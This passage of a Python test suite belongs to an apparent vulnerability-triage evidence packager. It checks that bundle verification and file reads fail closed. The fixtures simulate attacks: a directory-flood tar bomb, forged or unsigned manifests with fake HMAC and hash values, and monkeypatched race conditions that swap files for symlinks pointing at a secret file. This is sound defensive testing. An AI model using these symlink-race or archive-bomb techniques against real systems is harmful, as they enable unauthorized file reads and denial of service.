    with tarfile.open(fileobj=io.BytesIO(tgz_1), mode="r:gz") as tf:
        extracted = {m.name: m for m in tf.getmembers()}
        assert long_rel in extracted
        assert extracted[long_rel].mode == 0o644
        assert extracted["scripts/collect_linux_longhost.sh"].mode == 0o700

    # 4. Sealed bundle member-count parity (no >= off-by-one at exact cap)
    assert triage_packager._MAX_SEALED_BUNDLE_FILES == triage_packager.MAX_ARCHIVE_MEMBERS + 64
    total_bundle_files = len(triage_packager._list_bundle_dir_files_safe(bundle_dir, pfh=pfh))
    sums_line_count = len(
        [ln for ln in (bundle_dir / "SHA256SUMS").read_text(encoding="utf-8").splitlines() if ln]
    )
    assert sums_line_count == total_bundle_files - 2
    with monkeypatch.context() as mp:
        mp.setattr(triage_packager, "_MAX_SEALED_BUNDLE_FILES", total_bundle_files)
        assert verify_triage_evidence_bundle(bundle_dir, pfh=pfh)["verified"] is True
        assert verify_triage_evidence_bundle(archive_path, pfh=pfh)["verified"] is True
    with monkeypatch.context() as mp:
        mp.setattr(triage_packager, "_MAX_SEALED_BUNDLE_FILES", total_bundle_files - 1)
        with pytest.raises(ValueError, match="exceeds maximum"):
            verify_triage_evidence_bundle(archive_path, pfh=pfh)
        ver_dir_over = verify_triage_evidence_bundle(bundle_dir, pfh=pfh)
        assert ver_dir_over["verified"] is False
    with monkeypatch.context() as mp:
        mp.setattr(triage_packager, "_MAX_SEALED_BUNDLE_FILES", sums_line_count - 1)
        with pytest.raises(ValueError, match="SHA256SUMS exceeds maximum"):
            verify_triage_evidence_bundle(bundle_dir, pfh=pfh)

    # 5. Directory-flood tar bomb (> _MAX_SEALED_BUNDLE_FILES * 2 tar entries with 0 files) fails closed
    dir_bomb = tmp_path / "dir_bomb.tar.gz"
    with tarfile.open(dir_bomb, mode="w:gz") as tf:
        for i in range(12):
            di = tarfile.TarInfo(name=f"d_{i}")
            di.type = tarfile.DIRTYPE
            tf.addfile(di)
    with monkeypatch.context() as mp:
        mp.setattr(triage_packager, "_MAX_SEALED_BUNDLE_FILES", 5)
        with pytest.raises(ValueError, match="exceeds maximum of 10 tar entries"):
            verify_triage_evidence_bundle(dir_bomb, pfh=pfh)


def test_pack_rejects_dirty_output_dir_and_repo_blocks_verified_downgrade(tmp_path: Path) -> None:
    """F-PR-08 & F-PR-07: Non-empty output_dir rejected fail-closed; VERIFIED DB rows immutable against downgrade/tamper."""
    db = _create_test_db(
        tmp_path,
        run_id="run_fpr07_08",
        assets=[{"asset_id": "lin-immut", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-immut", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_fpr07_08", ml_mode="off")
        save_triage_run(db, run_id="run_fpr07_08", plan=plan)

        art_dir = tmp_path / "arts_immut"
        art_dir.mkdir()
        (art_dir / "linux_processes.json").write_text('[{"pid":1,"ppid":0,"name":"systemd"}]', encoding="utf-8")
        (art_dir / "linux_sockets.txt").write_text("tcp 0 0 0.0.0.0:443 LISTEN\n", encoding="utf-8")
        (art_dir / "linux_container_metadata.txt").write_text("0::/init.scope\n", encoding="utf-8")
        (art_dir / "linux_auth.log").write_text("Accepted publickey for ops\n", encoding="utf-8")
        (art_dir / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

        # F-PR-08: Pre-existing non-empty output_dir MUST fail closed
        dirty_dir = tmp_path / "dirty_output_dir"
        dirty_dir.mkdir()
        (dirty_dir / "stale_file.txt").write_text("leftover", encoding="utf-8")
        with pytest.raises(ValueError, match="non-empty output directory"):
            pack_triage_evidence(plan=plan, artifacts_source=art_dir, output_dir=dirty_dir)

        # F-PR-08: Pre-existing empty output_dir succeeds cleanly
        empty_dir = tmp_path / "empty_output_dir"
        empty_dir.mkdir()
        signed_manifest = pack_triage_evidence(
            plan=plan,
            artifacts_source=art_dir,
            output_dir=empty_dir,
            hmac_key="fpr07-signing-secret",
        )
        # Re-packing into the now-populated bundle directory fails closed
        with pytest.raises(ValueError, match="non-empty output directory"):
            pack_triage_evidence(plan=plan, artifacts_source=art_dir, output_dir=empty_dir)

        # F-PR-07: Invalid statuses rejected
        with pytest.raises(ValueError, match="PACKED.*VERIFIED"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=signed_manifest,
                status="PLANNED",
            )
        with pytest.raises(ValueError, match="PACKED.*VERIFIED"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=signed_manifest,
                status="INVALID_STATE",
            )

        # PLANNED -> PACKED -> PACKED -> VERIFIED transitions succeed (with case normalization)
        r1 = update_triage_run_evidence(
            db,
            run_id="run_fpr07_08",
            triage_id=plan["triage_id"],
            manifest=signed_manifest,
            status="packed",
        )
        assert r1["status"] == "PACKED"
        r2 = update_triage_run_evidence(
            db,
            run_id="run_fpr07_08",
            triage_id=plan["triage_id"],
            manifest=signed_manifest,
            status="PACKED",
        )
        assert r2["status"] == "PACKED"
        r3 = update_triage_run_evidence(
            db,
            run_id="run_fpr07_08",
            triage_id=plan["triage_id"],
            manifest=signed_manifest,
            status="verified",
        )
        assert r3["status"] == "VERIFIED"

        # Idempotent re-confirmation of identical VERIFIED manifest succeeds
        r4 = update_triage_run_evidence(
            db,
            run_id="run_fpr07_08",
            triage_id=plan["triage_id"],
            manifest=signed_manifest,
            status="VERIFIED",
        )
        assert r4["status"] == "VERIFIED"

        # Status downgrade VERIFIED -> PACKED rejected
        with pytest.raises(ValueError, match="downgrade VERIFIED"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=signed_manifest,
                status="PACKED",
            )

        # Mutated manifest_sha256 rejected
        bad_sha_manifest = json.loads(json.dumps(signed_manifest))
        bad_sha_manifest["integrity"]["payload_sha256"] = "0" * 64
        with pytest.raises(ValueError, match="manifest_sha256"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=bad_sha_manifest,
                status="VERIFIED",
            )

        # Mutated verdict rejected
        bad_verdict_manifest = json.loads(json.dumps(signed_manifest))
        bad_verdict_manifest["analysis"]["verdict"] = VERDICT_SUSPICIOUS
        with pytest.raises(ValueError, match="verdict"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=bad_verdict_manifest,
                status="VERIFIED",
            )

        # HMAC-signed -> unsigned downgrade rejected
        unsigned_manifest = json.loads(json.dumps(signed_manifest))
        unsigned_manifest["integrity"].pop("signature_alg", None)
        unsigned_manifest["integrity"].pop("hmac_sha256", None)
        with pytest.raises(ValueError, match="unsigned"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=unsigned_manifest,
                status="VERIFIED",
            )

        # Mutated HMAC digest rejected
        bad_mac_manifest = json.loads(json.dumps(signed_manifest))
        bad_mac_manifest["integrity"]["hmac_sha256"] = "f" * 64
        with pytest.raises(ValueError, match="HMAC"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=bad_mac_manifest,
                status="VERIFIED",
            )

        # Mutated manifest body (copying integrity hashes verbatim while forging analysis.hits) rejected
        forged_body_manifest = json.loads(json.dumps(signed_manifest))
        forged_body_manifest["analysis"]["hits"] = [
            {"rule_id": "forged_hit", "severity": "critical"}
        ]
        with pytest.raises(ValueError, match="mutate manifest body"):
            update_triage_run_evidence(
                db,
                run_id="run_fpr07_08",
                triage_id=plan["triage_id"],
                manifest=forged_body_manifest,
                status="VERIFIED",
            )

        # F-PR-08: Symlink output_dir fails closed
        if os.name == "posix":
            real_empty = tmp_path / "real_empty_out"
            real_empty.mkdir()
            sym_out = tmp_path / "sym_empty_out"
            os.symlink(real_empty, sym_out)
            with pytest.raises(ValueError, match="symlink"):
                pack_triage_evidence(plan=plan, artifacts_source=art_dir, output_dir=sym_out)
    finally:
        db.close()


def test_safe_read_regular_bytes_fails_closed_when_file_missing_at_lstat(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """F-PR-01-R1: Missing-at-lstat race & symlink swap with forbid_symlinks_read=False fail closed in safe_read_regular_bytes and _open_regular_archive_fd."""
    import logging

    from vulnparse_pin.io.pfhandler import PermFileHandler
    from vulnparse_pin.triage.packager import _open_regular_archive_fd
    from vulnparse_pin.triage.playbook_loader import (
        _stat_regular_before_open,
        safe_read_regular_bytes,
    )

    if os.name != "posix":
        return

    secret_file = tmp_path / "outside_secret.txt"
    secret_file.write_bytes(b"TOP_SECRET_MUST_NEVER_BE_READ\n")

    pfh_allow_sym = PermFileHandler(
        logging.getLogger("test_fpr01_r1"),
        allowed_roots=[tmp_path],
        enforce_roots_on_write=True,
        forbid_symlinks_read=False,
        forbid_symlinks_write=True,
        file_mode=0o600,
    )

    # 1a. Missing-at-lstat (inside _stat_regular_before_open) -> symlink planted before pfh.open_for_read
    race_target = tmp_path / "race_missing_read.txt"
    real_lstat = os.lstat
    real_open_for_read = pfh_allow_sym.open_for_read
    open_called = {"count": 0}
    lstat_hits = {"n": 0, "planted": False}

    def _lstat_then_plant_symlink_on_2nd(path_arg, *args, **kwargs):
        try:
            return real_lstat(path_arg, *args, **kwargs)
        except FileNotFoundError:
            if str(path_arg) == str(race_target):
                lstat_hits["n"] += 1
                if lstat_hits["n"] >= 2 and not lstat_hits["planted"]:
                    # Attacker plants symlink right after pre-open lstat observes ENOENT
                    lstat_hits["planted"] = True
                    os.symlink(secret_file, race_target)
            raise

    def _spy_open_for_read(path_arg, *args, **kwargs):
        open_called["count"] += 1
        return real_open_for_read(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _lstat_then_plant_symlink_on_2nd)
        mp.setattr(pfh_allow_sym, "open_for_read", _spy_open_for_read)
        with pytest.raises(ValueError, match="does not exist"):
            safe_read_regular_bytes(
                race_target,
                max_bytes=4096,
                label="race probe",
                pfh=pfh_allow_sym,
            )
    assert open_called["count"] == 0
    assert race_target.is_symlink()

    # 1b. Missing at check_no_symlinks_or_loops -> symlink planted before pre-open lstat -> still fails closed!
    race_target_b = tmp_path / "race_missing_between_checks.txt"
    open_called["count"] = 0
    planted_b = {"done": False}

    def _lstat_then_plant_symlink_on_1st(path_arg, *args, **kwargs):
        try:
            return real_lstat(path_arg, *args, **kwargs)
        except FileNotFoundError:
            if str(path_arg) == str(race_target_b) and not planted_b["done"]:
                planted_b["done"] = True
                os.symlink(secret_file, race_target_b)
            raise

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _lstat_then_plant_symlink_on_1st)
        mp.setattr(pfh_allow_sym, "open_for_read", _spy_open_for_read)
        with pytest.raises(ValueError, match="symlink"):
            safe_read_regular_bytes(
                race_target_b,
                max_bytes=4096,
                label="race probe b",
                pfh=pfh_allow_sym,
            )
    assert open_called["count"] == 0

    # 2. Missing-at-lstat -> symlink planted before pfh.open_for_read (_open_regular_archive_fd)
    race_archive = tmp_path / "race_missing_archive.tar.gz"
    open_called["count"] = 0
    arch_lstat_hits = {"n": 0, "planted": False}

    def _lstat_then_plant_arch_symlink(path_arg, *args, **kwargs):
        try:
            return real_lstat(path_arg, *args, **kwargs)
        except FileNotFoundError:
            if str(path_arg) == str(race_archive):
                arch_lstat_hits["n"] += 1
                if arch_lstat_hits["n"] >= 2 and not arch_lstat_hits["planted"]:
                    arch_lstat_hits["planted"] = True
                    os.symlink(secret_file, race_archive)
            raise

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _lstat_then_plant_arch_symlink)
        mp.setattr(pfh_allow_sym, "open_for_read", _spy_open_for_read)
        with pytest.raises(ValueError, match="does not exist"):
            _open_regular_archive_fd(race_archive, pfh=pfh_allow_sym)
    assert open_called["count"] == 0
    assert race_archive.is_symlink()

    # 3. Regular file at lstat -> swapped to symlink before pfh.open_for_read (forbid_symlinks_read=False)
    #    MUST fail closed via unconditional (lst.st_dev, lst.st_ino) == (fst.st_dev, fst.st_ino) check!
    swap_file = tmp_path / "swap_regular.txt"
    swap_file.write_bytes(b"benign-v1\n")

    def _swap_before_open(path_arg, *args, **kwargs):
        p = Path(path_arg)
        if p == swap_file:
            p.unlink()
            os.symlink(secret_file, p)
        return real_open_for_read(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(pfh_allow_sym, "open_for_read", _swap_before_open)
        with pytest.raises(ValueError, match="Concurrent file replacement"):
            safe_read_regular_bytes(
                swap_file,
                max_bytes=4096,
                label="swap probe",
                pfh=pfh_allow_sym,
            )

    swap_arch = tmp_path / "swap_archive.tar.gz"
    swap_arch.write_bytes(_build_deterministic_targz_bytes({"a.txt": b"ok"}))

    def _swap_arch_before_open(path_arg, *args, **kwargs):
        p = Path(path_arg)
        if p == swap_arch:
            p.unlink()
            os.symlink(secret_file, p)
        return real_open_for_read(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(pfh_allow_sym, "open_for_read", _swap_arch_before_open)
        with pytest.raises(ValueError, match="Concurrent file replacement"):
            _open_regular_archive_fd(swap_arch, pfh=pfh_allow_sym)

    # 4. Symlink handling in _stat_regular_before_open:
    #    forbid_symlinks=True rejects immediately; forbid_symlinks=False stats target,
    #    rejects hardlinked targets, and returns target inode stat_result for regular targets.
    sym_to_secret = tmp_path / "sym_to_secret.txt"
    os.symlink(secret_file, sym_to_secret)
    with pytest.raises(ValueError, match="symlink"):
        _stat_regular_before_open(sym_to_secret, label="sym test", forbid_symlinks=True)

    st_resolved = _stat_regular_before_open(sym_to_secret, label="sym test", forbid_symlinks=False)
    st_direct = os.stat(secret_file)
    assert (st_resolved.st_dev, st_resolved.st_ino) == (st_direct.st_dev, st_direct.st_ino)

    hl_alias = tmp_path / "secret_hl_alias.txt"
    os.link(secret_file, hl_alias)
    try:
        with pytest.raises(ValueError, match="hardlink"):
            _stat_regular_before_open(sym_to_secret, label="sym hl test", forbid_symlinks=False)
    finally:
        hl_alias.unlink()


def test_zero_pyyaml_imports_across_src_and_tests() -> None:
    """FV3-01: Enforce zero PyYAML (`import yaml` / `from yaml import ...`) across src/ and tests/."""
    import ast

    repo_root = Path(__file__).resolve().parent.parent
    violations: List[str] = []
    scanned = 0
    for root_name in ("src", "tests"):
        root_dir = repo_root / root_name
        assert root_dir.is_dir(), f"Expected directory: {root_dir}"
        for py_path in sorted(root_dir.rglob("*.py")):
            scanned += 1
            tree = ast.parse(py_path.read_text(encoding="utf-8"), filename=str(py_path))
            rel = py_path.relative_to(repo_root).as_posix()
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        if alias.name == "yaml" or alias.name.startswith("yaml."):
                            violations.append(f"{rel}:{node.lineno}: import {alias.name}")
                elif isinstance(node, ast.ImportFrom):
                    mod = node.module or ""
                    if node.level == 0 and (mod == "yaml" or mod.startswith("yaml.")):
                        violations.append(f"{rel}:{node.lineno}: from {mod} import ...")
    assert scanned > 0
    assert violations == [], f"Forbidden PyYAML imports detected: {violations}"
